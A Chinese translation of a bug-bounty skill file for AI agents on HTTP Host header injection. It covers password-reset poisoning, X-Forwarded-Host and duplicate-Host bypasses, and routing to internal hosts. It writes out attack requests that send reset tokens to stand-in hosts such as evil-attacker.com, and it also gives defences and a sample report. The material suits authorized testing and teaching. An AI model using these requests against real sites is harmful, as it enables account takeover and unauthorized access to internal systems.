---
name: host-header-injection-attacks
title: Host 头注入攻击
description: 利用对 HTTP Host 头的不安全处理来投毒密码重置、生成缓存投毒向量，或绕过内部路由限制。当 Web 应用根据客户端提供的任意 Host 头值动态生成 URL、链接或重定向，而不是依赖静态、可信的服务器配置时，使用本技能。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [host-header, password-reset-poisoning, ssrf, cache-poisoning, web-vulnerabilities, routing-bypass]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/host-header-injection-attacks/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Host 头注入攻击

## 使用场景
- 在测试会生成含“点击此处”链接邮件的密码重置功能时。
- 当应用根据 Host 头执行 HTTP 301/302 重定向回自身域名时。
- 用于绕过虚拟主机路由以访问内部开发服务器（例如访问未列出的 `admin.target.localhost`）。
- 用于结合 Web 缓存投毒，向无辜用户提供恶意绝对 URL。


## 前置条件
- 漏洞赏金项目提供的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：探测反射

```http
# 概念：HTTP 标准要求客户端提供 `Host` 头，以指明它想与哪个网站通信。
# 如果开发者动态使用该变量（例如 PHP 中的 `$_SERVER['HTTP_HOST']`）
# 而不是静态配置，我们就可以注入任意域名。

# 1. 标准请求
GET /login HTTP/1.1
Host: target.com

HTTP/1.1 200 OK
<link rel="stylesheet" href="https://target.com/style.css">

# 2. 注入请求（修改 Host 头）
GET /login HTTP/1.1
Host: evil-attacker.com

# 3. 分析响应
HTTP/1.1 200 OK
<link rel="stylesheet" href="https://evil-attacker.com/style.css">

# 严重漏洞：服务器盲目信任了我们的 Host 头来生成绝对 URL！
```

### 阶段 2：利用密码重置投毒（高影响）

```http
# 概念：密码重置会向受害者发送包含唯一令牌的邮件。
# 如果链接域名是通过 Host 头生成的，攻击者就能截获该令牌。

# 1. 攻击者为 victim@company.com 请求密码重置
POST /reset_password HTTP/1.1
Host: evil-attacker.com
Content-Type: application/x-www-form-urlencoded

email=victim@company.com

# 2. 后端发生了什么：
# 服务器生成令牌 `XYZ123`。
# 服务器构造邮件："Click here to reset: https://" + HTTP_HOST + "/reset?token=XYZ123"
# 后端向受害者发送邮件："Click here to reset: https://evil-attacker.com/reset?token=XYZ123"

# 3. 执行：
# 受害者收到来自 `noreply@company.com` 的合法邮件。
# 受害者点击了经过重度伪装的链接。
# 受害者的浏览器导航到 `evil-attacker.com/reset?token=XYZ123`。
# 攻击者记录该令牌，导航到 `target.com/reset?token=XYZ123`，修改受害者密码。账户接管！
```

### 阶段 3：绕过 Host 校验（X-Forwarded-Host）

```text
# 概念：某些服务器会严格校验 Host 头，一旦你修改它，就会返回 400 Bad Request
# 或路由到默认 404 页面。此时必须使用替代请求头。

# 请求 A（双重 Host 头 - 歧义路由）
GET /reset HTTP/1.1
Host: target.com
Host: evil.com

# 请求 B（绝对 URL 覆盖）
GET https://evil.com/reset HTTP/1.1
Host: target.com

# 请求 C（X-Forwarded / 前端代理覆盖）
# WAF 与代理通常信任 X-Forwarded-Host，并以其覆盖标准 Host 头。
GET /reset HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
X-Host: evil.com
X-Forwarded-Server: evil.com
```

### 阶段 4：访问内部管理面板（类 SSRF 的路由绕过）

```text
# 概念：假设 `target.com` 使用反向代理。内部工具位于 `admin.target.internal`。
# 如果你向公网 IP 发送请求，但提供内部 Host 头，代理可能会
# 将你路由到内部服务器。

POST / HTTP/1.1
Host: localhost
# 或
Host: admin.internal

# 响应：
HTTP/1.1 200 OK
<h2>Welcome to the Employee Intranet</h2>

# 你绕过了外部防火墙，访问了未路由的内部 VLAN。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Inject `Host: evil.com`] --> B{Does server respond with 200 OK?}
    B -->|Yes| C{Is evil.com reflected in the HTML response?}
    C -->|Yes| D[Test Password Reset Poisoning!]
    C -->|No| E[Test for Web Cache Poisoning]
    B -->|No (400/404/403)| F[Server validates Host header]
    F --> G[Inject `X-Forwarded-Host: evil.com`]
    G --> H{Reflected? If Yes -> Exploit}
```


## 🔵 蓝队检测与防御
- **绝对 URL**：确保 Web 应用依赖安全硬编码的配置变量（例如 `APP_URL="https://target.com"`）来定义所有动态链接、密码重置邮件与重定向的基础域名，而不是动态求值 HTTP `Host` 头。
- **将 Host 头加入白名单**：配置 Web 服务器（Nginx/Apache）依据预期顶级域名的白名单严格校验传入的 `Host` 头。若不匹配，则在请求进入后端应用处理逻辑之前即返回 `400 Bad Request`。
- **丢弃不安全的代理头**：如果应用并未明确要求用 `X-Forwarded-Host` 进行 CDN 路由，就在边缘负载均衡器上严格剥离它。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| Host 头 | HTTP/1.1 中强制性的请求头，用于指明客户端希望与哪个网站或域名通信 |
| 虚拟主机 | 在单个 IP 地址上运行多个网站，高度依赖 Host 头将流量路由到正确的后端目录 |
| X-Forwarded-Host | 一种非标准请求头，负载均衡器与 CDN 用它告知后端服务器客户端最初请求的 Host 头是什么 |

## 输出格式
```
漏洞赏金报告：密码重置投毒导致账户接管
==========================================================
漏洞：经由 Host 头注入的应用逻辑缺陷
严重程度：严重（CVSS 8.8）
目标：POST /auth/forgot_password

描述：
目标应用通过解析初始 HTTP 请求中提供的 `Host` 头，动态构造通过邮件投递的密码重置 URL。在发起密码重置时，将 `Host` 头篡改为攻击者控制的域名，服务器就会向受害者发送包含其安全有效性令牌的恶意链接。

复现步骤：
1. 为受害者的邮箱地址发起密码重置。
2. 拦截请求并修改 `Host` 头：
   POST /auth/forgot_password HTTP/1.1
   Host: attacker-log-server.com
3. 转发该请求。
4. 受害者收到来自 `support@target.com` 的官方邮件，其中包含链接：`https://attacker-log-server.com/auth/reset?token=SECRET_VALIDITY_TOKEN`。
5. 一旦访问该链接，令牌即被记录在攻击者的服务器上，从而实现即时账户接管。

影响：
严重的逻辑缺陷，可导致账户接管（ATO），仅需少量社会工程（受害者点击一封看起来合法的邮件链接）。
```


## 💰 行业赏金支付统计（2024-2025）

| 公司/平台 | 总支付额 | 单笔最高 | 年份 |
|-----------------|------------|---------------|------|
| **Google VRP** | $17.1M | $250,000（CVE-2025-4609 Chrome 沙箱逃逸） | 2025 |
| **Microsoft** | $16.6M | （未披露） | 2024 |
| **Google VRP** | $11.8M | $100,115（Chrome MiraclePtr 绕过） | 2024 |
| **HackerOne（所有项目）** | $81M | $100,050（加密公司） | 2025 |
| **Meta/Facebook** | $2.3M | 最高 $300K（移动端代码执行） | 2024 |
| **Crypto.com（HackerOne）** | $2M 项目 | 最高 $2M | 2024 |
| **1Password（Bugcrowd）** | 最高 $1M | $1M（Bugcrowd 历史最高） | 2024 |
| **Samsung** | 最高 $1M | $1M（严重移动端缺陷） | 2025 |

**关键结论**：仅 Google 一家在 2025 年就支付了 $17.1M — 同比增长 40%。Microsoft 支付了 $16.6M。
行业支付在增长，而不是减少。HackerOne 上的平均严重漏洞赏金：$3,700（2023 年）。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[HTTP Host header attacks](https://portswigger.net/web-security/host-header)
- OWASP：[Testing for Host Header Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/17-Testing_for_Host_Header_Injection)
- PayloadsAllTheThings：[Host Header Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Host%20Header%20Injection)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/host-header-injection-attacks/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
